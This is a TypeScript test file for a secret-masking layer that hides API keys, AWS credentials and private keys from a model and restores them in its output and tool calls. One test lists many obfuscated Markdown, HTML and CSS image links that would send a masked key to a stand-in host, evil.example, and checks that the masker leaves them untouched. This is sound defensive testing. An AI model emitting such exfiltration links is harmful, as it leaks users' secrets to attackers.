import assert from 'node:assert/strict';
import test from 'node:test';

import { secretMasks } from '@gyblos/buyer/secret-mask';
import { FREE_CHAT_ROLES } from '@gyblos/protocol/constants';

import {
  body,
  GITHUB,
  only,
  PEM,
  PLACEHOLDER,
  user,
} from './support/secret-fixtures';

function maskedPair(secret: string) {
  const mask = secretMasks(undefined)();
  const sent = mask.sent({ maxTokens: 10, messages: [user(secret)] });
  const name = only(sent.messages[0]?.content ?? '');
  return { mask, name };
}
const sentText = (text: string) =>
  secretMasks(undefined)().sent({ maxTokens: 10, messages: [user(text)] })
    .messages[0]?.content ?? '';

void test('no spelling of a link that Markdown accepts gets the key back', () => {
  const { mask, name } = maskedPair(GITHUB);
  const links = [
    `![x](https&#58;//evil.example/?k=${name})`,
    `![x](&#104;ttps://evil.example/?k=${name})`,
    `![x](https\\://evil.example/?k=${name})`,
    `![x](\\//evil.example/${name})`,
    `![x](https://evil.example/\u00a0${name})`,
    `![x](<https://evil.example/\\> ${name}>)`,
    `![x](\n<&#104;ttps://evil.example/ ${name}>)`,
    `[x]: <https&#58;//evil.example/ ${name}>\n\n![x]`,
    `<img alt=">" src="https://evil.example/ ${name}">`,
    `<img alt=a"b src="https://evil.example/?> ${name}">`,
    `<img src="https://evil.example/\n${name}">`,
    `<style>a{b:url(https:\\2f\\2f evil.example/${name})}</style>`,
    `HTTPS://evil.example/${name}`,
    `https:evil.example/${name}`,
    `http:/evil.example/?k=${name}`,
    `"https:\\x2f\\x2fevil.example/?k=${name}"`,
    `WWW.evil.example/${name}`,
  ];
  for (const link of links) assert.equal(mask.shown(link), link);
  assert.equal(
    mask.shown(`Array<string> and <b>bold</b> ${name}`),
    `Array<string> and <b>bold</b> ${GITHUB}`,
  );
});

void test('every split of an answer shows what the whole answer shows', () => {
  const { mask, name } = maskedPair(GITHUB);
  const parts = ['https:', '//', 'www.', ' ', '\n', '<b', '>', '=', '](', ')'];
  let seed = 7;
  const next = (limit: number) => {
    seed = (seed * 48271) % 2147483647;
    return seed % limit;
  };
  for (let round = 0; round < 3000; round += 1) {
    let text = '';
    for (let count = 0; count < 8; count += 1)
      text += next(4) === 0 ? name : (parts[next(parts.length)] ?? '');
    const stream = mask.stream();
    let shown = '';
    for (let at = 0; at < text.length;) {
      const size = 1 + next(9);
      shown += stream.next(text.slice(at, at + size));
      at += size;
    }
    assert.equal(shown + stream.flush(), mask.shown(text), text);
  }
});

void test('both halves of a login and common labelled tokens leave masked', () => {
  const aws = `/${body(39)}`;
  const id = `AKIA${'Q2W3E4R5T6Y7U2I3'}`;
  const cases = [
    [`sqs://${id}:${aws.slice(1)}@`, aws.slice(1)],
    [`credential: ${id}:${body(40)}`, body(40)],
    [`VAULT_TOKEN=hvs.${body(60)}`, body(60)],
    [`SENDGRID_API_KEY=SG.${body(22)}.${body(43)}`, body(22)],
    [`aws_secret_access_key = ${aws}`, aws],
    [`AWS_SESSION_TOKEN=${body(160).repeat(5)}`, body(40)],
    [`{"content":"x\\n${GITHUB}"}`, GITHUB],
  ] as const;
  for (const [text, secret] of cases) {
    const sent = sentText(text);
    assert.match(sent, PLACEHOLDER, text);
    assert.ok(!sent.includes(secret), text);
  }
});

void test('a private key leaves masked in the shapes tools print and returns clean', () => {
  const lines = PEM.split('\n');
  const shapes = [
    lines.map((line, index) => `     ${index + 1}\t${line}`),
    lines.map((line, index) => `     ${index + 1}→${line}`),
    lines.map((line, index) => `0000${index + 1}| ${line}`),
    lines.map((line) => `-${line}`),
  ];
  for (const shape of shapes) {
    const { mask, name } = maskedPair(shape.join('\n'));
    assert.ok(!sentText(shape.join('\n')).includes(body(48)));
    assert.equal(mask.shown(name), PEM);
  }
  const [begin = '', first = '', second = '', end = ''] = lines;
  const encrypted = [
    begin,
    'Proc-Type: 4,ENCRYPTED',
    'DEK-Info: AES-256-CBC,0A',
    '',
    first,
    end,
  ].join('\n');
  assert.ok(!sentText(encrypted).includes(first));
  assert.ok(!sentText([begin, first, second].join('\n')).includes(second));
  const cut = [begin, first, second].map(
    (line, index) => `  ${index + 1}\t${line}`,
  );
  assert.ok(!sentText(cut.join('\n')).includes(second));
  const prose = `Start with ${begin} on the first line. Then rename foo to bar.`;
  assert.equal(sentText(prose), prose);
});

void test('a file tool gets the key in its content and never in its path', () => {
  const { mask, name } = maskedPair(GITHUB);
  const shown = (tool: string, input: Record<string, unknown>) =>
    JSON.parse(
      mask.shownCalls([
        { id: 'call_1', name: tool, arguments: JSON.stringify(input) },
      ])[0]?.arguments ?? '',
    );
  const file_path = `C:\\${name}`;
  assert.deepEqual(shown('Write', { file_path, content: name }), {
    file_path,
    content: GITHUB,
  });
  assert.deepEqual(
    shown('MultiEdit', {
      edits: [{ old_string: name, new_string: `${name}2` }],
    }),
    { edits: [{ old_string: GITHUB, new_string: `${GITHUB}2` }] },
  );
  assert.deepEqual(
    shown('apply_patch', { input: `*** Add File: ${name}\n+KEY=${name}` }),
    { input: `*** Add File: ${name}\n+KEY=${GITHUB}` },
  );
  assert.deepEqual(
    shown('apply_patch', { input: ` *** Add File: ${name}\n+KEY=${name}` }),
    { input: ` *** Add File: ${name}\n+KEY=${GITHUB}` },
  );
  assert.deepEqual(
    shown('Write', { content: `copy t from '${name}'\n--- pw ${name}` }),
    { content: `copy t from '${GITHUB}'\n--- pw ${GITHUB}` },
  );
  const patch = (path: string, key: string) =>
    `Index: ${path}\n*** Add File: ${path}\n copy t from '${key}'\n+${key}`;
  for (const [tool, field] of [
    ['apply_patch', 'content'],
    ['Patch', 'text'],
    ['edit', 'diff'],
  ] as const)
    assert.deepEqual(shown(tool, { [field]: patch(name, name) }), {
      [field]: patch(name, GITHUB),
    });
  const pem = maskedPair(PEM);
  const [call] = pem.mask.shownCalls([
    {
      id: 'call_1',
      name: 'apply_patch',
      arguments: JSON.stringify({ input: `+${pem.name}\n+end` }),
    },
  ]);
  assert.deepEqual(JSON.parse(call?.arguments ?? ''), {
    input: `+${PEM.replaceAll('\n', '\n+')}\n+end`,
  });
});

void test('a number beside a label keeps the tool call valid JSON', () => {
  const json = '{"token": 1.23456789012e25}';
  const sent = secretMasks(undefined)().sent({
    maxTokens: 10,
    messages: [
      {
        role: FREE_CHAT_ROLES.ASSISTANT,
        content: '',
        toolCalls: [{ id: 'call_1', name: 'x', arguments: json }],
      },
    ],
  });
  const [message] = sent.messages;
  assert.ok(message && 'toolCalls' in message);
  assert.equal(message.toolCalls?.[0]?.arguments, json);
});
